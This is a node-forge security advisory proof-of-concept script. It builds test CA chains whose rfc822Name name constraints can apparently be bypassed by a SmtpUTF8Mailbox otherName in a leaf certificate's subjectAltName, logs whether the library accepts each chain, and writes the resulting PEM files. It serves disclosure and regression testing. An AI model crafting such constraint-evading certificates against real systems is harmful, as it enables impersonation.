// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-8vcw-c7rf-mfwq
//
// @m0nk3ygod
//
// Regression tests: tests/unit/x509.js ("SmtpUTF8Mailbox otherNames").
//
// Run: node tests/pocs/ghsa-8vcw-c7rf-mfwq.js
// (writes PEM files to the current directory)

// rfc822Name name constraints vs. a SmtpUTF8Mailbox otherName (RFC 9598) in the leaf's subjectAltName.
// Writes PEM files to the current directory so another implementation can check the same certificates.
const forge = require('../..');
const fs = require('fs');
const {pki, asn1} = forge;
const U = asn1.Class.UNIVERSAL, CS = asn1.Class.CONTEXT_SPECIFIC, T = asn1.Type;
const seq = (...c) => asn1.create(U, T.SEQUENCE, true, c);
const der = a => asn1.toDer(a).getBytes();
const rfc822 = v => asn1.create(CS, 1, false, v);                              // GeneralName rfc822Name [1]
const smtpUtf8 = v => asn1.create(CS, 0, true, [                              // GeneralName otherName [0]
  asn1.create(U, T.OID, false, asn1.oidToDer('1.3.6.1.5.5.7.8.9').getBytes()),   // id-on-SmtpUTF8Mailbox
  asn1.create(CS, 0, true, [asn1.create(U, T.UTF8, false, forge.util.encodeUtf8(v))])]);
const nameConstraints = (tag, base) => ({id: '2.5.29.30', critical: true,       // tag 0 = permitted, 1 = excluded
  value: der(seq(asn1.create(CS, tag, true, [seq(rfc822(base))])))});
const san = gn => ({id: '2.5.29.17', critical: false, value: der(seq(gn))});
const CA = [{name: 'basicConstraints', cA: true, critical: true}, {name: 'keyUsage', keyCertSign: true, critical: true}];
let serial = 1;
function make(cn, issuer, exts) {
  const keys = pki.rsa.generateKeyPair({bits: 1024, e: 0x10001});
  const c = pki.createCertificate();
  c.publicKey = keys.publicKey;
  c.serialNumber = (serial++).toString(16).padStart(2, '0');
  c.validity.notBefore = new Date(Date.now() - 864e5);
  c.validity.notAfter = new Date(Date.now() + 365 * 864e5);
  c.setSubject([{name: 'commonName', value: cn}]);
  c.setIssuer(issuer ? issuer.cert.subject.attributes : c.subject.attributes);
  c.setExtensions(exts);
  c.sign(issuer ? issuer.keys.privateKey : keys.privateKey, forge.md.sha256.create());
  return {cert: c, keys};
}
const root = make('Root', null, CA);
const subExcluded = make('Sub CA excluded', root, CA.concat([nameConstraints(1, 'evil.example')]));
const subPermitted = make('Sub CA permitted', root, CA.concat([nameConstraints(0, 'good.example')]));
fs.writeFileSync('root.pem', pki.certificateToPem(root.cert));
const cases = [
  ['1', 'excluded evil.example,  rfc822Name      a@evil.example (control)', subExcluded, rfc822('a@evil.example')],
  ['2', 'excluded evil.example,  SmtpUTF8Mailbox jos\u00e9@evil.example', subExcluded, smtpUtf8('jos\u00e9@evil.example')],
  ['3', 'permitted good.example, rfc822Name      a@evil.example (control)', subPermitted, rfc822('a@evil.example')],
  ['4', 'permitted good.example, SmtpUTF8Mailbox jos\u00e9@evil.example', subPermitted, smtpUtf8('jos\u00e9@evil.example')],
  ['5', 'permitted good.example, SmtpUTF8Mailbox jos\u00e9@good.example (control)', subPermitted, smtpUtf8('jos\u00e9@good.example')],
];
for (const [id, title, sub, gn] of cases) {
  const leaf = make('leaf ' + id, sub, [{name: 'basicConstraints', cA: false, critical: true}, san(gn)]);
  // re-read from PEM so that the verified objects are what a receiver would parse
  const chain = [leaf.cert, sub.cert].map(c => pki.certificateFromPem(pki.certificateToPem(c)));
  let verdict;
  try { verdict = pki.verifyCertificateChain(pki.createCaStore([pki.certificateToPem(root.cert)]), chain) ? 'accepted' : 'rejected'; }
  catch (e) { verdict = 'rejected (' + (e.message || e) + ')'; }
  console.log(id + '. ' + title + ' -> node-forge: ' + verdict);
  fs.writeFileSync(id + '_leaf.pem', pki.certificateToPem(leaf.cert));
  fs.writeFileSync(id + '_sub.pem', pki.certificateToPem(sub.cert));
}
